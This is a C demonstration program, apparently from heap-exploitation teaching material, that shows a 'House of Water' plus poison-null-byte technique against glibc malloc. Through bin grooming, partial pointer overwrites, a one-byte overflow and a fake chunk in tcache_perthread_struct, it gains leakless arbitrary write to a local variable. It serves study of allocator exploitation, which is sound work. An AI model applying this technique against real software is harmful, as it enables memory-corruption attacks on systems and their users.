#include <stdio.h>
#include <stdlib.h>
#include <stdint.h>
#include <assert.h>
#define ull uint64_t
#define do(n) for(int i=0;i<n;i++)
#define int3() __asm__("int3")
#define malloci(x) malloc((x) - 0x8)
#define u(x) ((ull)(x) - 0x10)

char filler[0x5000] = {0}; // this is to help heap base always be 0x0000 in gdb

int main(){
    setbuf(stdin, NULL);
    setbuf(stdout, NULL);
    
    ull target __attribute__ ((aligned (0x10)));
    target = 0x1234;
    printf("HOUSE OF WATER x POISON NULL BYTE COMBO\n");
    printf("This house achieves LEAKLESS arbitrary write with ONLY a poison null byte (einherjar-like) primitive!\n\n");
    printf("We want to change target (%p) = %p.\n", &target, target);
    
    printf("Allocating 7x 0x90 chunks to fill tcache later.\n");
    ull* ptrs[7];
    do(7) ptrs[i] = malloci(0x90);
    printf("Heap base: %p\n", u(ptrs[0]) - 0x290);
    assert(((u(ptrs[0]) - 0x290) & 0xffff) == 0);
    printf("Allocating `middle` chunk, this will be later used in the unsorted bin.\n");
    ull* middle = malloci(0x90);
    
    printf("Allocating chunk size 0xf8f0 to ensure `prev` starts at an address with LSB 0x0000.\n");
    malloci(0xf8f0); //assume heap starts at 0x0000
    
    printf("Allocating `prev` and `victim`, `prev` will later be made to overlap with a chunk.\n");
    ull* prev = malloci(0x510);
    printf("`prev` allocated at %p.\n", u(prev));
    assert((u(prev) & 0xffff) == 0);
    ull* victim = malloci(0x500);
    malloci(0x20);
    
    printf("Allocating chunks `a` and `b`, these will be used to groom largebin.\n");
    ull* a = malloci(0x500);
    malloci(0x20);
    ull* b = malloci(0x520);
    malloci(0x20);
    
    printf("\n\nNow heap looks like this:\n"
           "tcache_perthread_struct (0x290)\n"
           "ptrs (0x90 x 7)\n"
           "middle (0x90) @ %p\n"
           "buffer chunk (0xf8f0)\n"
           "prev (0x510) @ %p\n"
           "victim (0x500) @ %p\n"
           "guard chunk (0x20)\n"
           "a (0x500) @ %p\n"
           "guard chunk (0x20)\n"
           "b (0x520) @ %p\n"
           "guard chunk (0x20)\n\n",
          u(middle), u(prev), u(victim), u(a), u(b));

    printf("Now we free `a`, `b`, `prev`.\n");
    free(a);
    free(b);
    free(prev);
    
    printf("Now unsorted bin has head <-> prev [0x510] <-> b [0x520] <-> a [0x500].\n");
    // unsorted bin: head -> prev [0x510] -> b [0x520] -> a [0x500]
    
    printf("Allocating a large chunk to trigger sorting...\n");
    malloci(0x1000); // trigger sorts
    printf("Now all chunks have been moved to large bin, which has:\n"
           "head <-> b [0x520] <-> prev [0x510] <-> a [0x500]\n");
    printf("Our goal in doing this, is to populate prev.fd_nextsize and prev.bk_nextsize with valid pointers.\n");
    printf("These pointers will help us later, when we move it to the unsorted bin, they happen to be where fd and bk of the fake chunk are!\n\n");
    // now largebin has: head -> b [0x520] -> prev [0x510] -> a [0x500]
    
    printf("Now, we withdraw `prev` from largebin as `prev2`.\n");
    printf("Now largebin has: head <-> b [0x520] <-> a [0x500]\n");
    ull* prev2 = malloci(0x510);
    printf("\nprev2:\n"
           "fd: %p (a)\n"
           "bk: %p (b)\n"
           "fd_nextsize: %p (a)\n"
           "bk_nextsize: %p (b)\n\n",
           prev2[0], prev2[1], prev2[2], prev2[3]);
    printf("Now, create a fake chunk at `prev.data` @ %p\n\n", u(prev) + 0x10);
    // now largebin has: head -> b [0x520] -> a [0x500]
    prev2[1] = 0x501; // set size of fake chunk
    prev2[160] = 0x500; // set prev_size
    printf("fake chunk:\n"
           "size: %p\n"
           "fd: %p (a)\n"
           "bk: %p (b)\n\n",
           prev2[1], prev2[2], prev2[3]);
    
    ull* b2 = malloci(0x520);
    // now largebin has: head -> a [0x500]
    printf("Now, we withdraw `b` from largebin as `b2`.\n");
    printf("Originally, `b2` has a fd pointer of %p (a).\n", b2[0]);
    // make lsb of ptr in b2 0x0010
    ((unsigned char*)b2)[0] = 0x10;
    ((unsigned char*)b2)[1] = 0x00;
    printf("We perform a partial override, resulting in it becoming %p (fake chunk).\n", b2[0]);
    printf("This will allow us to bypass the chunk->bk->fd == chunk check later on.\n\n");
    
    printf("Now, let's move `a` and `victim` to unsorted bin.\n");
    printf("We do this to populate bk pointer of `a`.\n");
    printf("Now unsorted has: head <-> victim <-> a.\n\n");
    void* tmp = malloci(0x500);
    free(tmp); // a moved to unsorted
    free(victim);
    
    printf("a:\n"
           "fd: %p\n"
           "bk: %p (victim)\n\n",
           a[0], a[1]);

    // unsorted: head -> victim -> a
    printf("Reclaiming `a` as `a2`...\n");
    ull* a2 = malloci(0x500);
    // unsorted: head -> victim
    // make lsb of bk ptr in a2 0x0010
    ((unsigned char*)a2)[8] = 0x10;
    ((unsigned char*)a2)[9] = 0x00;
    printf("We perform a partial override, resulting in a2.bk becoming %p (fake chunk).\n", a[1]);
    printf("This will allow us to bypass the chunk->fd->bk == chunk check later on.\n\n");
    
    printf("Now, we reclaim `victim` as `victim2`...\n");
    ull* victim2 = malloci(0x500);
    printf("VULNERABILITY: we override LSB of `victim2` size with 0x00!\n");
    printf("Original size: %p\n", victim2[-1]);
    // VULN!!!!!
    ((unsigned char*)prev2)[0x508] = 0x00;
    // VULN!!!!!
    printf("New size: %p\n\n", victim2[-1]);
    
    printf("Now we free `victim2`, and since prev_in_use == 0, we perform back consolidation!\n");
    
    free(victim2);
    ull* playground = malloci(0xa00);
    printf("Now, we claim `playground` @ %p, this gives us overlapping chunks!\n\n", u(playground));
    printf("Now heap looks like this:\n"
           "tcache_perthread_struct (0x290)\n"
           "ptrs (0x90 x 7)\n"
           "middle (0x90) @ %p\n"
           "buffer chunk (0xf8f0)\n"
           "prev2 (0x510) @ %p - this contains the playground chunk\n"
           "playground (0xa00) @ %p\n"
           "guard chunk (0x20)\n"
           "a (0x500) @ %p\n"
           "guard chunk (0x20)\n"
           "b (0x520) @ %p\n"
           "guard chunk (0x20)\n\n",
          u(middle), u(prev2), u(playground), u(a2), u(b2));

    printf("We now undo our vuln, setting prev_in_use of `victim2` to 0x01 through `playground`, this is to prevent glibc from trying to consolidate the (invalid) chunk later!\n");
    // consolidation will be attempted when we free `middle` later if we don't do this, next(next(chunk)).prev_in_use == 0 then will try to consolidate `prev2`, fails invalid
    ((unsigned char*)playground)[0x4f8] = 0x01;
    printf("Now we can free `playground`, leaving a 0xA00 chunk in unsorted bin, ripe for remaindering!\n");
    free(playground);

    ull* offset = malloci(0x890);
    ull* start = malloci(0x90);
    ull* midguard = malloci(0x20);
    ull* end = malloci(0x90);
    ull* closer = malloci(0x30);
    printf("We allocate the offset, start, midguard, end, and closer chunks.\n");
    printf("Now heap looks like this:\n"
           "tcache_perthread_struct (0x290)\n"
           "ptrs (0x90 x 7)\n"
           "middle (0x90) @ %p\n"
           "buffer chunk (0xf8f0)\n"
           "prev2 (0x510) @ %p\n"
           "offset (0x890) @ %p\n"
           "start (0x90) @ %p\n"
           "midguard (0x20) @ %p\n"
           "end (0x90) @ %p\n"
           "closer (0x30) @ %p\n"
           "guard chunk (0x20)\n\n",
          u(middle), u(prev2), u(offset), u(start), u(midguard), u(end), u(closer));

    printf("Now, using prev2, we override the size of `offset`.\n");
    printf("Old size: %p\n", prev2[1]);
    prev2[1] = 0xa01;
    printf("New size: %p\n", prev2[1]);
    printf("Freeing `offset`, we have effectively crafted another `playground` in the unsorted bin!\n\n");
    free(offset);

    offset = malloci(0x890 + 0x10);
    ull* start2 = malloci(0x90);
    ull* midguard2 = malloci(0x20);
    ull* end2 = malloci(0x90);
    ull* closer2 = malloci(0x20);
    
    printf("Now heap looks like this:\n"
           "tcache_perthread_struct (0x290)\n"
           "ptrs (0x90 x 7)\n"
           "middle (0x90) @ %p\n"
           "buffer chunk (0xf8f0)\n"
           "prev2 (0x510) @ %p\n"
           "(\n"
           "    offset (old) (0x890) @ %p\n"
           "    start (0x90) @ %p\n"
           "    midguard (0x20) @ %p\n"
           "    end (0x90) @ %p\n"
           "    closer (0x30) @ %p\n"
           ")\n",
           u(middle), u(prev2), u(offset), u(start), u(midguard), u(end), u(closer));

    printf("(\n"
           "    offset (0x8a0) @ %p\n"
           "    start2 (0x90) @ %p\n"
           "    midguard2 (0x20) @ %p\n"
           "    end2 (0x90) @ %p\n"
           "    closer2 (0x20) @ %p\n"
           ")\n"
           "guard chunk (0x20)\n\n",
          u(offset), u(start2), u(midguard2), u(end2), u(closer2));
    printf("We have essentially constructed the groundwork to perform the free(ptr-0x10) primitive required in House of Water!!!\n\n");

    size_t ck_sz = 0x20080 - 0x290 - 0xf8f0 - 0x90 * 8 - 0x10 - 0x8a0 - 0x90 - 0x20 - 0x90 - 0x20 - 0x20 - 0x500 - 0x20 - 0x520 - 0x20 - 0x1000 - 0x10;
    printf("Now, we allocate a chunk of size %p such that next chunk's data starts at tcache_perthread_struct + 0x20080\n", ck_sz);
    malloci(ck_sz); // alloc chunk such that next chunk's data starts at tcache_perthread_struct + 0x20080
    ull* fake_data = malloci(0x20);
    printf("fake_data allocated at %p.\n", u(fake_data));
    printf("This is to ensure the chunksize (p) != prev_size (next_chunk (p)) check passes.\n\n");
    // build prev_size, size
    fake_data[0] = 0x20000;
    fake_data[1] = 0x20;

    printf("Now, using prev2, we override the size of `offset` again.\n");
    printf("Old size: %p\n", prev2[1]);
    prev2[1] = 0xa01;
    printf("New size: %p\n", prev2[1]);
    free(offset);
    playground = malloci(0xa00); // we allow offset size to be corrupted, not a big deal
    printf("We collect `playground` at %p, this is to allow us to trivially attack metadata of all chunks!\n\n", u(playground));
    
    printf("We modify the size of `start` such that it goes into the 0x30 tcache, this will act as the bk pointer in our tcache_perthread_struct chunk later.\n");
    printf("Old size: %p\n", playground[(0x890 - 0x8) / 8]);
    playground[(0x890 - 0x8) / 8] = 0x31; // touch size of start
    printf("New size: %p\n\n", playground[(0x890 - 0x8) / 8]);
    printf("Note that freeing it will cause tcache to override the size of `start2`, so we need to fix that.\n");
    printf("Old size: %p\n", playground[(0x8a0 - 0x8) / 8]);
    free(start); // throw start into 0x30 tcache
    printf("Size after freeing: %p (tcache_key)\n", playground[(0x8a0 - 0x8) / 8]);
    playground[(0x8a0 - 0x8) / 8] = 0x91; // repair size of start2
    printf("Repaired size: %p\n\n", playground[(0x8a0 - 0x8) / 8]);
    
    printf("Do something similar with `end` and `end2`, this will act as the fd pointer later.\n\n");
    playground[(0x890 + 0x90 + 0x20 - 0x8) / 8] = 0x21; // touch size of end
    free(end); // throw end into 0x20 tcache
    playground[(0x8a0 + 0x90 + 0x20 - 0x8) / 8] = 0x91; // repair size of end2
    
    printf("Now, we place chunks into the 0x3e0 and 0x3f0 tcaches, this will create a fake `size` in our tcache_perthread_struct chunk.\n");
    
    // fill in bits in tcache_perthread
    tmp = malloci(0x3e0);
    free(tmp);
    tmp = malloci(0x3f0);
    void* tmp2 = malloci(0x3f0);
    free(tmp);
    free(tmp2);
    
    ull* tpt = (((ull)middle) & ~0xffff) + 0x80;
    printf("\ntcache_perthread_struct fake chunk @ %p:\n"
           "size: %p\n"
           "fd: %p (end)\n"
           "bk: %p (start)\n\n",
           tpt, tpt[1], tpt[2], tpt[3]);
    
    printf("Now all the preparation and metadata faking is complete!\n");
    printf("We fill in the 0x90 tcache by freeing the 7x 0x90 chunks we allocated earlier.\n");
    do(7) free(ptrs[i]); // fill 0x90 tcache
    printf("Now we free the end, middle, start chunks.\n");
    free(end2);
    free(middle);
    free(start2);
    printf("Unsorted bin now has: head <-> start <-> middle <-> end\n\n");
    
    printf("We override the LSB of start.fd to 0x0080. This makes it point to our fake chunk in tcache_perthread_struct!\n");
    printf("Old fd: %p\n", start2[0]);
    // override lsb of start.fd to 0xa080
    ((unsigned char*)(playground + ((0x8a0) / 8)))[0] = 0x80;
    ((unsigned char*)(playground + ((0x8a0) / 8)))[1] = 0x00;
    printf("New fd: %p\n", start2[0]);
    
    printf("Do the same for end.bk.\n\n");
    // override lsb of end.bk to 0xa080
    ((unsigned char*)(playground + ((0x8a0 + 0x8 + 0x90 + 0x20) / 8)))[0] = 0x80;
    ((unsigned char*)(playground + ((0x8a0 + 0x8 + 0x90 + 0x20) / 8)))[1] = 0x00;
    
    printf("Our exploit is nearly done! Unsorted bin now has: head <-> start [0x90] <-> tcache_perthread_struct [0x20000] <-> end [0x90].\n\n");
    ull* hacker = malloci(0x1000);
    printf("We claim the `hacker` chunk from unsorted bin by allocating an arbitrary size >0x90 and <0x20000.\n");
    printf("hacker @ %p => allocated within tcache_perthread_struct!\n", hacker);
    printf("Modifying hacker[7], this allows us to change the head pointer for the 0x90 tcache!\n");
    printf("Original value: %p\n", hacker[7]);
    hacker[7] = &target;
    printf("New value: %p\n\n", hacker[7]);
    printf("Now, the next malloc(0x90) will deliver us this controlled pointer!!!\n");
    ull* hacked = malloci(0x90);
    printf("target @ %p\n", &target);
    printf("malloc(0x90 - 8) @ %p\n\n", hacked);
    assert(hacked == &target);
    printf("We can now control `target`!!!\n");
    printf("Old value: %p\n", target);
    hacked[0] = 0x1337;
    printf("New value: %p\n", target);
    assert(target == 0x1337);
}